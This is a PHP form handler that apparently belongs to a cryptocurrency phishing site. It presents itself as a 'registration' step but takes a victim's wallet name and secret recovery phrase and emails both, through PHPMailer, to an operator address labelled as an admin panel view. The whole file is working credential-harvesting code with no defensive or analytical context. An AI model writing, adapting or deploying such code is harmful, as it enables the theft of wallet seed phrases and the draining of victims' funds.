













<?php 
 
use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\Exception;

require_once 'PHPMailer/Exception.php';
require_once 'PHPMailer/PHPMailer.php';
require_once 'PHPMailer/SMTP.php';



if ( !empty($_POST) && $_SERVER["REQUEST_METHOD"] === 'POST' && !empty($_POST['action']) && $_POST['action'] === 'registration' ) {
 
   /*@ Perform backend validation */
   $errors = '';
 
   $wallet_name = $_POST['wallet_name'];
    
   $secret_phrase = $_POST['secret_phrase'];

   if ( empty($_POST['secret_phrase']) ) {
      $errors .= '<li>secret_phrase Name is required</li>';
   }
 
//    $lastName = $_POST['last_name'];
//    if ( empty($_POST['last_name']) ) {
//       $errors .= '<li>Last Name is required</li>';
//    }
 


try {
    
    
        $mail = new PHPMailer(true);
    

    //Recipients
 
    
     $mail->setFrom('support@bullcrestcopy.com', 'RO Daos');
            $mail->addAddress('support@bullcrestcopy.com');
   
        
    // Content
    $mail->Subject = "Welcome to Daos!";
    $mail->isHTML(true);
    $mail->Body = "
    
      
            Hello Admin, 
                           <br>
                          the Informations
                           <br>
                           Your Information:
                           
                           <br>
                             
                           <br><b> Name:</b> $wallet_name
                          <br> <b>Details:</b> $secret_phrase

                         <br>
                         
                         <br>Admin Panel View, You alone can view this
                         <br>
                         
                         <br>
                    Best Regards
                    
        

    ";
    $mail->AltBody = "
     
    $secret_phrase   -. $wallet_name
                    To view the message, please use an HTML compatible email viewer.
                    
    
    ";

    $mail->send();
    


    $firstname = '';
    $username = '';
 
} catch (Exception $e) {
//	$msg = "Message could not be sent. Mailer Error: {$mail->ErrorInfo}";
//header("Location: reginfo.php?email=$email");
   // $msg = "You have been registered Successfully! You can log in now!";
}




   if ( empty($errors) ) {
 
      /*@ Save your data in database and return respose */
      http_response_code( 200 );
     // echo json_encode( [ 'msg' => 'Your registration has successfully done' ] );
      echo json_encode( [ 'msg' => $secret_phrase.$wallet_name ] );
   } else {
 
      /*@ Return errors */
 
      http_response_code( 406 ); 
      echo json_encode( [ 'msg' => $errors ] );
   }
 
}
